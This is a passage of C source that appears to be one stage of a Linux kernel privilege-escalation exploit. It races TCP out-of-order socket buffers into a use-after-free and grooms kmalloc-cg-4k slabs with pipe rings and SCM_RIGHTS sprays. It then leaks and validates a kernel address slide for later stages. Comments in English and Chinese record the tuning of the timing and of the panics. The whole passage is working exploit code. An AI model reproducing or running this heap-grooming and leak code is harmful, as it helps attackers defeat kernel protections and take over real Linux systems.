	if (atomic_load_explicit(&stage->aux_argument.l_done,
				 memory_order_acquire) == 0 ||
	    atomic_load_explicit(&stage->aux_argument.error,
				 memory_order_acquire) != 0)
		distinct_quarantine("leak aux L reclaim failed", false);
	fprintf(stderr, "LEAKMARK l_sent\n");
	/* Immediately hand phase 2 to the aux thread: close q_fd and send
	 * aux B on q_cpu without a scheduling point in between, so B remains
	 * within aux L's initial cwnd and its fclone allocation pops the
	 * just-freed stale slot. */
	stage->aux_argument.close_fd = stage->race.q_fd;
	atomic_store_explicit(&stage->aux_argument.phase, 2,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.phase);
	{
		uint64_t b_end = deadline_after_ms(BARRIER_TIMEOUT_MS);
		while (atomic_load_explicit(&stage->aux_argument.b_done,
					    memory_order_acquire) == 0) {
			if (stopping() || monotonic_ns() >= b_end)
				break;
			sched_yield();
		}
	}
	if (atomic_load_explicit(&stage->aux_argument.b_done,
				 memory_order_acquire) == 0 ||
	    atomic_load_explicit(&stage->aux_argument.error,
				 memory_order_acquire) != 0) {
		if (atomic_load_explicit(&stage->aux_argument.q_closed,
					 memory_order_acquire) == 0)
			distinct_quarantine("leak Q close failed", false);
		distinct_quarantine("leak B reclaim failed", false);
	}
	stage->race.q_fd = -1;
	fprintf(stderr, "LEAKMARK q_closed\n");
	fprintf(stderr, "LEAKMARK b_done\n");
	if (stage->decoys.count != 0) {
		uint64_t df_t0 = monotonic_ns();
		unsigned int ds;
		int decoy_bad;

		ds = decoy_fire_b(&stage->decoys, q_cpu);
		fprintf(stderr,
			"DECOY_FIRE stage=A pairs=%u sent=%u ooo=%u err_pairs=%u incomplete=%d incomplete_n=%u us=%llu\n",
			stage->decoys.count, ds, stage->decoys.ooo,
			stage->decoys.err_pairs,
			stage->decoys.incomplete ? 1 : 0,
			stage->decoys.incomplete_count,
			(unsigned long long)((monotonic_ns() - df_t0) / 1000U));
		decoy_bad = stage->decoys.incomplete ||
			ds != stage->decoys.count ||
			stage->decoys.ooo < stage->decoys.count ||
			stage->decoys.err_pairs != 0U;
		stage->aux_argument.decoys = NULL;
		if (decoy_bad) {
			fprintf(stderr,
				"DECOY_INCOMPLETE stage=%u incomplete=%u; abandoning leak victim without purge\n",
				stage_index, stage->decoys.incomplete_count);
			atomic_store_explicit(&stage->aux_argument.release, 1,
					      memory_order_release);
			distinct_futex_wake(&stage->aux_argument.release);
			thread_error = pthread_join(stage->aux_thread, NULL);
			if (thread_error != 0)
				distinct_quarantine(
					"leak decoy-incomplete aux join failed",
					false);
			stage->aux_joined = true;
			stage->race.victim_fd = -1;
			decoy_park(&stage->decoys);
			return false;
		}
	}
	{
		unsigned int aooo = 0;
		unsigned int armem = 0, ablk = 0;
		int q1 = 0;
		(void)ioctl(stage->aux.rx, FIONREAD, &q1);
		(void)read_ooo_packets(stage->aux.rx, &aooo);
		aux_before_ok =
			read_socket_meminfo(stage->aux.rx, &armem, &ablk) == 0;
		aux_rmem_before = aux_before_ok ? armem : 0;
		aux_blk_before = aux_before_ok ? ablk : 0;
		fprintf(stderr, "LEAKAUX before_purge ooo=%u rmem=%u bl=%u fionread=%d\n",
			aooo, aux_rmem_before, aux_blk_before, q1);
	}
	{
		int vr = diag_prepurge(stage->race.victim_fd, 2, stage_index,
				       stage->race.attempt);

		if (vr == 0) {
			fprintf(stderr,
				"LEAK_VERIFY_MISS stage=%u attempt=%u; abandoning victim without purge\n",
				stage_index, stage->race.attempt);
			atomic_store_explicit(&stage->aux_argument.release, 1,
					      memory_order_release);
			distinct_futex_wake(&stage->aux_argument.release);
			thread_error = pthread_join(stage->aux_thread, NULL);
			if (thread_error != 0)
				distinct_quarantine(
					"leak verify-miss aux join failed",
					false);
			stage->aux_joined = true;
			stage->race.victim_fd = -1;
			decoy_park(&stage->decoys);
			return false;
		}
		if (vr < 0) {
			decoy_park(&stage->decoys);
			pause_retain("verify_error");
		}
		if (vr == 2) {
			fprintf(stderr,
				"LEAK_VERIFY_REQUIRED stage=%u attempt=%u; refusing unverified purge\n",
				stage_index, stage->race.attempt);
			decoy_park(&stage->decoys);
			pause_retain("verify_required");
		}
	}
	if (connect(stage->race.victim_fd, &unspecified,
		    sizeof(unspecified)) != 0)
		distinct_quarantine("leak natural stale purge failed", false);
	fprintf(stderr, "LEAKMARK victim_purge\n");
	{
		unsigned int aooo = 0;
		unsigned int armem = 0, ablk = 0;
		(void)read_ooo_packets(stage->aux.rx, &aooo);
		aux_after_ok =
			read_socket_meminfo(stage->aux.rx, &armem, &ablk) == 0;
		aux_rmem_after = aux_after_ok ? armem : 0;
		aux_blk_after = aux_after_ok ? ablk : 0;
		fprintf(stderr, "LEAKAUX after_purge ooo=%u rmem=%u bl=%u\n",
			aooo, aux_rmem_after, aux_blk_after);
	}
	aux_skb_freed = aux_before_ok && aux_after_ok &&
		aux_rmem_before != 0U && aux_rmem_after == 0U;
	fprintf(stderr,
		"LEAKAUX_PURGE aux_freed=%d before_ok=%d after_ok=%d\n",
		aux_skb_freed ? 1 : 0, aux_before_ok ? 1 : 0,
		aux_after_ok ? 1 : 0);
	fd_budget = pipe_budget_from_rlimit();
	if (fd_budget < FULL_LEAK_PIPE_COUNT)
		distinct_quarantine("leak pipe fd budget insufficient", false);
	stage->pipes = calloc(FULL_LEAK_PIPE_COUNT, sizeof(*stage->pipes));
	if (stage->pipes == NULL)
		distinct_quarantine("leak pipe descriptor allocation failed", false);
	for (i = 0; i < FULL_LEAK_PIPE_COUNT; i++) {
		stage->pipes[i][0] = -1;
		stage->pipes[i][1] = -1;
	}
	stage->pipes_made = create_pipes(stage->pipes,
					 FULL_LEAK_PIPE_COUNT);
	if (stage->pipes_made != FULL_LEAK_PIPE_COUNT) {
		unsigned int pi;

		for (pi = 0; pi < stage->pipes_made; pi++) {
			if (stage->pipes[pi][0] >= 0)
				(void)close(stage->pipes[pi][0]);
			if (stage->pipes[pi][1] >= 0)
				(void)close(stage->pipes[pi][1]);
			stage->pipes[pi][0] = -1;
			stage->pipes[pi][1] = -1;
		}
		free(stage->pipes);
		stage->pipes = NULL;
		stage->pipes_made = 0;
		distinct_quarantine("default pipe precreation failed", false);
	}
	fprintf(stderr, "LEAKMARK pipes_created\n");
	{
		unsigned int shrunk = full_shrink_leak_pipes(stage->pipes,
							     stage->pipes_made);

		fprintf(stderr, "LEAKMARK pipes_shrunk=%u\n", shrunk);
	}

	atomic_store_explicit(&stage->aux_argument.release, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.release);
	thread_error = pthread_join(stage->aux_thread, NULL);
	if (thread_error != 0)
		distinct_quarantine("leak aux join failed", false);
	stage->aux_joined = true;
	fprintf(stderr, "LEAKMARK aux_joined\n");
	/* 1.86: kmalloc-cg-4k 的 SCM 填充（8192 条 sendmsg，实测 0.12s）改成
	 * 后台线程，在下面这段 settle 睡眠里做——它必须在 pipe resize 之前、
	 * victim 页释放（L 的 ACK）之前完成；此窗口里主线程只做 OOO 读取、
	 * 摘 filter、等重传，不会产生 kmalloc-cg-4k 的分配/释放，所以填充
	 * 结果不会被冲掉。线程自己绑 q_cpu，沿用原来的单 CPU 语义。 */
	scm_arg.cpu = q_cpu;
	scm_started = (pthread_create(&scm_tid, NULL, leak_scm_drain_thread,
				      &scm_arg) == 0);
	/* 1.90: 这里原来固定睡 50ms 只是给后台 SCM 填充线程一个起跑距离；
	 * 它真正的完成点由下面 wait_for_all_acked 之前的 pthread_join 保证，
	 * 而中间还隔着 L 的整段重传等待（≈210ms），所以 50ms 是纯空等。
	 * 缩到 10ms（LEAK_SCM_HEADSTART_US 可覆盖）。 */
	{
		const char *hs = getenv("LEAK_SCM_HEADSTART_US");
		unsigned long hv = hs != NULL ? strtoul(hs, NULL, 0) : 1000UL;

		if (hv > 0)
			usleep(hv);
	}

	error_number = read_ooo_packets(stage->aux.rx, &aux_ooo);
	if (error_number != 0)
		aux_ooo = 0;
	fprintf(stderr, "LEAKAUX final_ooo=%u\n", aux_ooo);
	error_number = detach_filter(stage->aux.rx);
	if (error_number != 0)
		distinct_quarantine("leak filter detach failed", false);
	/* 1.98: 1.97 的「补短段触发 L 快重传」已删除 —— 那 4 个 OOO 段会插进
	 * aux.rx 那棵还挂着悬空节点（B：已被 victim purge 放掉、slot 又被
	 * spray 重占）的 out_of_order_queue，rb 插入/旋转会去摸被覆盖的
	 * rbnode → 直接 panic（和 1.87 那次 0.4s 恐慌同一机理）。这段只能
	 * 等 RTO 硬底 ~200ms，别再想绕。 */
	error_number = wait_for_queued_bytes(
		stage->aux.rx, (int)(FULL_LEAK_LOST_SIZE + FULL_LEAK_AUX_B_SIZE),
		deadline_after_ms(RETRANSMIT_TIMEOUT_MS), &queued);
	if (error_number != 0)
		distinct_quarantine("leak retransmit failed", false);
	error_number = set_integer_option(stage->aux.rx, IPPROTO_IP,
					  IP_MINTTL, 200);
	if (error_number != 0)
		distinct_quarantine("leak reset shield failed", false);
	/* Pack kmalloc-cg-4k (SCM_RIGHTS scm_fp_list) immediately before the
	 * target order-3 page is released: doing this before the ~200 ms
	 * L-retransmit wait lets background frees repopulate partial slabs,
	 * so the pipe rings reuse old objects instead of requesting the
	 * just-freed page.
	 * 1.86: 填充已经在 aux_joined 后起了线程，这里只等它收尾。 */
	if (scm_started) {
		int jr = pthread_join(scm_tid, NULL);

		if (jr != 0)
			distinct_quarantine(
				"leak scm drain join failed",
				false);
	} else {
		(void)full_scm_drain_prepare();
	}
	error_number = wait_for_all_acked(stage->aux.tx,
					  deadline_after_ms(BARRIER_TIMEOUT_MS),
					  &unacked);
	if (error_number != 0)
		distinct_quarantine("leak cumulative ACK failed", false);
	error_number = consume_exact(stage->aux.rx, FULL_LEAK_LOST_SIZE);
	if (error_number != 0)
		distinct_quarantine("leak L consume failed", false);
	fprintf(stderr, "LEAKMARK ack\n");
	if (getenv("CLOSE_AUXTX") && stage->aux.tx >= 0) {
		(void)close(stage->aux.tx);
		stage->aux.tx = -1;
		fprintf(stderr, "LEAKMARK aux_tx_closed\n");
	}
	if (getenv("SPRAY_PAGES")) {
		unsigned long n = strtoul(getenv("SPRAY_PAGES"), NULL, 0);
		static void *spray_hold;
		size_t len = n * 4096UL;
		unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
					MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (p != MAP_FAILED) {
			for (size_t k = 0; k < len; k += 4096UL) p[k] = 0x5a;
			spray_hold = p;
			fprintf(stderr, "LEAKMARK sprayed_pages=%lu\n", n);
		}
	}

	stage->pipes_resized = full_resize_leak_pipes(stage->pipes,
						      stage->pipes_made);
	if (stage->pipes_resized < FULL_LEAK_MIN_RESIZED_PIPES) {
		fprintf(stderr,
			"LEAK_PIPES insufficient resized=%u min=%u\n",
			stage->pipes_resized, FULL_LEAK_MIN_RESIZED_PIPES);
		full_leak_fail_cleanup(stage, old_cpu, morph_cpu, v_cpu, q_cpu);
		return false;
	}
	stage->pipes_filled = fill_pipes(stage->pipes, stage->pipes_resized);
	if (stage->pipes_filled != stage->pipes_resized) {
		fprintf(stderr,
			"LEAK_PIPES fill_failed filled=%u resized=%u\n",
			stage->pipes_filled, stage->pipes_resized);
		full_leak_fail_cleanup(stage, old_cpu, morph_cpu, v_cpu, q_cpu);
		return false;
	}
	fprintf(stderr, "LEAKMARK pipes_filled\n");

	error_number = full_scan_leak_payload(stage->aux.rx, &candidate);
	fprintf(stderr, "LEAKMARK scan_done\n");
	if (error_number != 0) {
		full_leak_fail_cleanup(stage, old_cpu, morph_cpu, v_cpu, q_cpu);
		return false;
	}
	if (!distinct_validate_slide(candidate, validated_slide)) {
		full_leak_fail_cleanup(stage, old_cpu, morph_cpu, v_cpu, q_cpu);
		return false;
	}
	{
		unsigned int made = stage->pipes_made;
		unsigned int closed;
		int cleanup_cpu = -1;

		/* Free the cg-4k pipe rings away from the Stage B/C reclaim
		 * CPUs: closing ~250 order-3 pipe slabs on q_cpu drains PCP
		 * high-order state right before the Stage B stale-slab reclaim
		 * and makes the target order-2 page get discarded to buddy and
		 * coalesced. */
		cleanup_cpu = full_leak_cleanup_cpu(old_cpu, morph_cpu,
						    v_cpu, q_cpu);
		if (cleanup_cpu >= 0)
			(void)pin_current_thread(cleanup_cpu);
		closed = full_close_leak_pipes(stage);
		if (closed != 2U * made)
			distinct_quarantine("valid leak pipe close incomplete",
					    false);
		/* Also free the Stage A decoy fclone objects away from q_cpu:
		 * 8192 pairs release ~750 order-2 fclone slabs, and doing that
		 * on q_cpu right before Stage B floods its PCP order-2 list
		 * and forces the stale slab page out to buddy. */
		decoy_dispose_after_purge(&stage->decoys, q_cpu);
		if (cleanup_cpu >= 0)
			(void)pin_current_thread(q_cpu);
	}
	/* Keep the SCM_RIGHTS drain pool alive through Stage B/C: closing
	 * its 12288 messages frees ~1500 order-3 cg-4k slabs plus AF_UNIX
	 * skbs on q_cpu and destabilizes the PCP lists Stage B relies on.
	 * release_safe_pools() frees it at exit/pause. */
	stage->candidate_valid = true;
	return true;
}
